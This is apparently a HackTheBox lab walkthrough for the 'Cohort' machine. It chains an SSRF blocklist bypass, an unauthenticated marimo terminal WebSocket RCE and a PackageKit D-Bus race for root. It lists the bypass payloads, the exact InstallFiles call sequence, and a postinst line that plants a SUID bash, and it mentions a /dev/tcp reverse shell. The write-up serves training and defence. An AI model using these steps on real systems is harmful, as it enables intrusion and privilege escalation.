# HackTheBox — Cohort Walkthrough

## Machine Info
- IP: 10.129.244.174
- Hostname: cohort.htb (resolves independently via HTB's internal DNS/rDNS)
- OS: Linux (Ubuntu 24.04.4 LTS, kernel 6.8.0-136-generic)
- Difficulty: Medium/Hard (chained SSRF -> pre-auth notebook RCE -> D-Bus race-condition LPE)

## Summary
Cohort Analytics is a marketing site with a "Client Insights" portal that lets visitors register
a report-source URL for validation. The validation endpoint (`/api/validate`, backed by a small
Flask-like service on `127.0.0.1:5000`) is a server-side URL fetcher with an incomplete loopback
blocklist — it blocks the literal strings `127.0.0.1`, `localhost`, and `::1`, but not alternate
representations of the same address (`0.0.0.0`, octal `0177.0.0.1`, decimal `2130706433`). Using
this SSRF, an internal-only nginx `/status` endpoint discloses the site's upstream architecture,
including a hidden vhost (`nb-<random>.cohort.htb`) proxying to a `marimo` Python notebook server
on `127.0.0.1:8888`. That marimo instance (version 0.20.4) is vulnerable to CVE-2026-39987, a
pre-authentication RCE in its `/terminal/ws` WebSocket endpoint, which never validates the auth
token that gates every other route — connecting directly hands back a live PTY as the `marimo`
system user. From there, local enumeration ruled out the usual quick wins (no useful SUID/SGID,
no cron/timer jobs, no reusable leaked credentials, sudo requires a password we never found), but
the box has PackageKit 1.2.8 installed, which is vulnerable to CVE-2026-41651 ("Pack2TheRoot"): a
TOCTOU bug in PackageKit's D-Bus transaction handling lets an unprivileged, session-less local user
race an `InstallFiles()` call with a "safe" flag (which the vulnerable code path never re-authorizes)
against a second call carrying real install flags, resulting in a malicious `.deb` being installed as
root with no polkit authentication ever actually completing. The payload package's postinst script
drops a SUID-root copy of `bash`, giving a trivial `root` shell.

## Reconnaissance
Full TCP port sweep (`nmap -p- --min-rate 3000 -T4`) found only three open ports:

```
22/tcp  open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.18
80/tcp  open  http     nginx 1.24.0 (Ubuntu)  -> redirects to https
443/tcp open  ssl/http nginx 1.24.0 (Ubuntu)
```

`-sC -sV` on 443 showed a TLS cert with SAN `DNS:cohort.htb, DNS:*.cohort.htb` — a wildcard cert is
a strong signal that vhost-based subdomains are part of the design, worth fuzzing/hunting for later.
Web was clearly the only meaningful attack surface, so enumeration started there.

## Enumeration

**Marketing site / SPA.** `https://cohort.htb/` serves a single-page app ("Cohort Analytics") whose
bundle (`/assets/app.js`, ~120KB) is obfuscated with a javascript-obfuscator-style string-array
scheme — static `grep` for route/API strings came back empty. Rendering it in headless Chromium
(`chromium --headless --dump-dom`) was necessary to see the real DOM, which revealed a
`/portal.html` "Client Insights" page: a form to "Register a report source URL", POSTing
`{url, format}` JSON to `/api/validate`. Page copy explicitly says "internal and loopback addresses
are rejected" — a direct hint that a URL-fetching backend with a security filter exists.

**SSRF confirmation.** Pointing the `url` field at an attacker-controlled `http.server` listener
confirmed the backend does a real, synchronous outbound fetch (`User-Agent: CohortInsights/1.0
(+source-validator)`) and reflects the response body back in a `preview` JSON field — a full SSRF
with response disclosure, not blind.

**Blocklist bypass.** Testing loopback representations against the filter:

| Payload | Result |
|---|---|
| `127.0.0.1`, `localhost`, `[::1]` | Blocked |
| `0.0.0.0` | **Bypassed** |
| `0177.0.0.1` (octal) | **Bypassed** |
| `2130706433` (decimal) | **Bypassed** |

Root cause, later confirmed by reading the backend source directly (`/opt/cohort-insights/insights_api.py`,
world-readable): `BLOCKED_HOSTS = {"localhost", "127.0.0.1", "::1", "0:0:0:0:0:0:0:1"}` — a literal
string-equality blocklist with no address normalization/resolution, the textbook SSRF-filter mistake.

**Internal architecture disclosure.** `https://cohort.htb/status` returns 403 externally (nginx IP
ACL), but fetched via the SSRF bypass (`http://0.0.0.0/status`) it returns 200 with JSON listing
three upstreams: `marketing` (static site), `insights-api` (the Flask validator on
`127.0.0.1:5000`), and `notebooks` — a hidden vhost `nb-<random>.cohort.htb` proxying to
`127.0.0.1:8888` (default Jupyter/marimo port), flagged "internal analyst workspace, not for
external use."

**Notebook fingerprinting.** The hidden vhost was directly reachable externally (no IP ACL, unlike
`/status`) and redirected to `/auth/login`, whose page title is literally "marimo" with a
password/token field — confirming a marimo reactive-notebook instance gates the workspace.

## Exploitation (Foothold)

**Vulnerability:** CVE-2026-39987 (GHSA-2679-6mx9-h9xc, CVSS 9.3) — marimo <= 0.20.4's
`/terminal/ws` WebSocket endpoint never calls `validate_auth()` (unlike the sibling `/ws` endpoint),
so any WebSocket client can connect and receive a live PTY with zero authentication, even with a
password/token configured.

**Confirmation & exploitation:** connected directly with the `websocket-client` Python library to
`wss://nb-<random>.cohort.htb/terminal/ws` — no auth headers or cookies sent. The handshake
completed (no 401/403), and the server immediately streamed a shell banner
(`marimo@cohort:~$`). Sending `id\n` returned `uid=1000(marimo) gid=1000(marimo) groups=1000(marimo)`.
This is a pre-auth RCE, matching the version confirmed later in the notebook source
(`__generated_with = "0.20.4"`) and via `pip list`.

A reusable helper (`loot/run_cmd.py`) was built that opens a fresh `/terminal/ws` connection per
command, wraps commands in unique sentinel markers, strips ANSI/PTY control codes, and returns
clean stdout — used as the working shell for the rest of the engagement (an attempted classic
`bash -i >&/dev/tcp/...` reverse shell worked once but wasn't practical to drive interactively in
this tooling environment).

## Privilege Escalation

Local enumeration as `marimo` (uid 1000) ruled out the usual fast paths:
- `sudo -n -l` → "a password is required" (marimo *has* a sudoers entry, but it needs a password
  we never located — the leaked marimo notebook access token, `YKQ6iPyO5kusNx0BpVAPfjP5`, does
  **not** double as the Linux password; tested and confirmed wrong).
- SUID/SGID binaries and file capabilities are all stock Ubuntu — nothing custom.
- No custom cron jobs, no systemd timers, no writable root-owned files outside marimo's own home/venv.
- `/opt/cohort-insights/insights_api.py` (the SSRF target) is world-readable but is a dead end for
  further privesc — pure URL fetcher, no command injection surface, runs as a separate `insights`
  service account (uid 996) with no accessible credentials.
- `/etc/laurel/config.toml` (audit-log enrichment) referenced a `/root/maint-*.sh` script pattern
  that looked promising but turned out to be generic default config boilerplate, not tied to an
  actual file on this box (confirmed post-root: no such file exists in `/root`).

**Vulnerability:** CVE-2026-41651 ("Pack2TheRoot") — a TOCTOU (time-of-check-time-of-use) bug in
PackageKit's D-Bus transaction handling, affecting PackageKit >= 1.0.2 and <= 1.3.4 (fixed in
1.3.5). This box runs `packagekit 1.2.8-2ubuntu1.2`, squarely in the vulnerable range. PackageKit's
transaction handler unconditionally overwrites cached transaction flags on every `InstallFiles()`
call without re-validating the transaction's state. The vulnerable code treats "safe" flags
(`SIMULATE`, `ONLY_DOWNLOAD`) as not requiring a full polkit re-authorization; an attacker calls
`InstallFiles()` once with a safe flag, then immediately again with real/no flags referencing a
malicious package, and the scheduler executes using the last-written (real) flags — installing an
arbitrary, untrusted `.deb` as root, with no admin authentication ever actually completing. This
works for any local unprivileged user, no active login session or extra group membership required
(confirmed on this box: `loginctl` shows no session for the marimo PTY, yet the D-Bus call still
succeeded).

**Why it works here specifically:** this box's own polkit policy (`/usr/share/polkit-1/actions/
org.freedesktop.packagekit.policy`) requires `auth_admin`/`auth_admin_keep` for real package
installs — but the bug is a *code-level* bypass of that check, not a lenient policy, so the strict
policy setting doesn't protect against it.

**Exploitation steps:**
1. Confirmed prerequisites on target as `marimo`: `python3 -c "from gi.repository import Gio,
   GLib"` succeeds (PyGObject present), `dpkg-deb` present, D-Bus system bus reachable
   (`/run/dbus/system_bus_socket`).
2. Non-destructive sanity check: called `CreateTransaction` on `org.freedesktop.PackageKit` over
   the system bus — succeeded immediately with no auth prompt, confirming the service is reachable.
3. Built two minimal `.deb` packages with `dpkg-deb`: a benign dummy, and a payload whose
   `postinst` script runs `install -m 4755 /bin/bash /tmp/.suid_bash`.
4. Called `CreateTransaction`, then fired two async `InstallFiles()` D-Bus calls back-to-back on
   the same transaction: `(flags=4 [ONLY_DOWNLOAD], [dummy.deb])` immediately followed by
   `(flags=0 [real install], [payload.deb])`, then flushed the connection.
5. Within a couple of seconds, `/tmp/.suid_bash` appeared as a SUID-root binary (mode `104755`,
   owner uid 0).
6. Ran `/tmp/.suid_bash -p -c 'id'` (`-p` tells bash not to drop the elevated privilege) →
   `euid=0(root)`.
7. Cleaned up the SUID binary, both `.deb` files, and exploit/enumeration scratch files from
   `/tmp` after confirming root.

## Flags
- user.txt: obtained by reading `/home/marimo/user.txt` (group-readable by `marimo`) immediately
  after the CVE-2026-39987 pre-auth RCE gave a shell as `marimo`.
- root.txt: obtained by reading `/root/root.txt` via the SUID-root bash produced by the
  CVE-2026-41651 PackageKit TOCTOU exploit.

## Lessons & Techniques
- **Incomplete SSRF blocklists (CWE-918):** blocking a handful of literal strings
  (`127.0.0.1`, `localhost`) is not equivalent to blocking "the loopback address" — any encoding
  the underlying HTTP/URL library will still resolve (`0.0.0.0`, octal, decimal, IPv6-mapped forms,
  `[::]`, etc.) sails through. The fix is to parse and normalize the host to a real IP address and
  check it against `ipaddress.ip_address(...).is_private/is_loopback`, not string-match the raw
  input.
- **Missing authentication for critical function (CWE-306):** CVE-2026-39987 is a classic case of
  one endpoint (`/ws`) doing the right thing (calling `validate_auth()`) while a sibling endpoint
  (`/terminal/ws`) with equal or greater power was added later and simply forgot the check. Always
  audit *every* route in a service for consistent enforcement, not just the "main" ones.
  Fixed in marimo 0.23.0.
- **TOCTOU in privileged D-Bus/polkit services (CWE-367):** CVE-2026-41651 shows that authorization
  checks performed at one point in a request's lifecycle (transaction creation/flag-setting) are
  worthless if privileged state can be mutated again before the action actually executes. This is
  the same class of bug as classic setuid TOCTOU races, just at the D-Bus/service-broker layer
  instead of the filesystem layer. Real-world relevance: this affects any distro shipping PackageKit
  1.0.2-1.3.4 (many desktop and some server Ubuntu/Fedora/Debian installs) — patched in 1.3.5.
- **Practical technique:** when static analysis of an obfuscated JS bundle is a dead end, render it
  in a real (headless) browser and read the DOM/behavior instead of fighting the obfuscation.
- **Practical technique:** when interactive shells (nc reverse shell) aren't practical to drive in a
  given tooling environment, a small wrapper that re-connects per command and extracts output via
  unique sentinel markers is a reliable substitute — just remember the PTY echoes the input line
  back too, so match on the *last* occurrence of your marker, not the first.
